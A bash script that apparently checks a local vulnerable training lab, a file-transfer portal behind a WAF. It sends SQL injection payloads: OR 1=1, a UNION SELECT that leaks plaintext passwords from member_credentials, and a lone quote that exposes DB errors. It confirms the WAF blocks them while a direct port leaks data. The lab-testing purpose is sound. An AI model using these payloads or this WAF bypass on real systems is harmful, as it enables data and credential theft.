#!/usr/bin/env bash
set -euo pipefail

cd "$(dirname "$0")/.."

WAF_PORT="${LAB_WAF_PORT:-20520}"
DIRECT_PORT="${LAB_DIRECT_PORT:-20521}"
TMP_BODY="$(mktemp)"
trap 'rm -f "$TMP_BODY"' EXIT

echo "=== [0] Readiness check (http://127.0.0.1:${WAF_PORT}/ready) ==="
READY_OK=0
for _ in $(seq 1 25); do
  RESP="$(curl -s -m 2 "http://127.0.0.1:${WAF_PORT}/ready" || true)"
  if printf '%s' "$RESP" | python3 -c 'import sys,json
try:
    d=json.load(sys.stdin)
except Exception:
    sys.exit(1)
sys.exit(0 if d.get("service")=="jusnity-transfer-portal-lab" and d.get("mode")=="vulnerable" and d.get("files_seeded")==10 else 1)' 2>/dev/null; then
    READY_OK=1
    break
  fi
  sleep 1
done
if [ "$READY_OK" != "1" ]; then
  echo "ERROR: jusnity-transfer-portal-lab (mode=vulnerable, main) did not become ready on port ${WAF_PORT}" >&2
  echo "LAST_READY_RESPONSE: ${RESP:-<none>}" >&2
  echo "HINT: 別ブランチ（solution: mode=fixed）や別サービスが同じポートで動いていないか確認してください" >&2
  exit 1
fi
echo "READY: jusnity-transfer-portal-lab mode=vulnerable files_seeded=10"
echo ""

check_case() {
  local label="$1" url="$2" param="$3" expected_code="$4" mode="$5"
  local got_code
  got_code="$(curl -sS -o "$TMP_BODY" -w '%{http_code}' -G "$url" --data-urlencode "ref_code=${param}")"
  echo "=== ${label} ==="
  cat "$TMP_BODY"; echo ""
  echo "HTTP_STATUS:${got_code}"
  if [ "$got_code" != "$expected_code" ]; then
    echo "CHECK FAILED (${label}): expected HTTP ${expected_code}, got ${got_code}" >&2
    exit 1
  fi
  python3 - "$TMP_BODY" "$mode" <<'PY'
import json, sys
body = open(sys.argv[1], encoding="utf-8").read()
mode = sys.argv[2]
try:
    data = json.loads(body)
except Exception as e:
    print(f"CHECK FAILED: body is not JSON ({e})", file=sys.stderr); sys.exit(1)
if mode == "normal_1":
    if not (data.get("count") == 1 and data["items"][0]["ref_code"] == "TRF-000001"):
        print("CHECK FAILED: expected exactly 1 normal record TRF-000001", file=sys.stderr); sys.exit(1)
elif mode == "waf_403":
    if data.get("error") != "blocked_by_waf":
        print("CHECK FAILED: expected blocked_by_waf", file=sys.stderr); sys.exit(1)
elif mode == "dump_10":
    if data.get("count") != 10:
        print(f"CHECK FAILED: expected 10 dumped rows, got {data.get('count')}", file=sys.stderr); sys.exit(1)
elif mode == "error_leak":
    if not (data.get("error") == "sql_error" and str(data.get("detail", "")).strip()):
        print("CHECK FAILED: expected DB error detail (sql_error + detail) in response", file=sys.stderr); sys.exit(1)
elif mode == "union_cred":
    leaked = [it for it in data.get("items", []) if str(it.get("file_name", "")).startswith("Init-Pass-")]
    if not leaked:
        print("CHECK FAILED: expected member_credentials assigned_password to leak via UNION", file=sys.stderr); sys.exit(1)
else:
    print(f"CHECK FAILED: unknown mode {mode}", file=sys.stderr); sys.exit(1)
PY
  echo ""
}

check_case "[1] WAF経由(:${WAF_PORT})で正常な受付コード検索 -> 1件返る" \
  "http://127.0.0.1:${WAF_PORT}/api/v1/transfer/lookup" "TRF-000001" "200" "normal_1"

check_case "[2] WAF経由(:${WAF_PORT})でSQLインジェクション送信 -> 403で遮断される" \
  "http://127.0.0.1:${WAF_PORT}/api/v1/transfer/lookup" "TRF-000001' OR '1'='1' -- " "403" "waf_403"

check_case "[3] WAF非経由(:${DIRECT_PORT})へ直接SQLインジェクション送信 -> 転送ファイル全10件が流出" \
  "http://127.0.0.1:${DIRECT_PORT}/api/v1/transfer/lookup" "TRF-000001' OR '1'='1' -- " "200" "dump_10"

check_case "[4] WAF非経由(:${DIRECT_PORT})へUNION SELECT送信 -> 相乗りの会員資格情報表(member_credentials)の平文パスワードが流出" \
  "http://127.0.0.1:${DIRECT_PORT}/api/v1/transfer/lookup" \
  "' UNION SELECT login_id, display_name, assigned_password, member_kind, registered_on::text FROM member_credentials -- " \
  "200" "union_cred"

check_case "[5] WAF非経由(:${DIRECT_PORT})へシングルクォート1つを送信 -> 500でDBエラー詳細(例外文字列)が応答に出る" \
  "http://127.0.0.1:${DIRECT_PORT}/api/v1/transfer/lookup" "'" "500" "error_leak"

echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
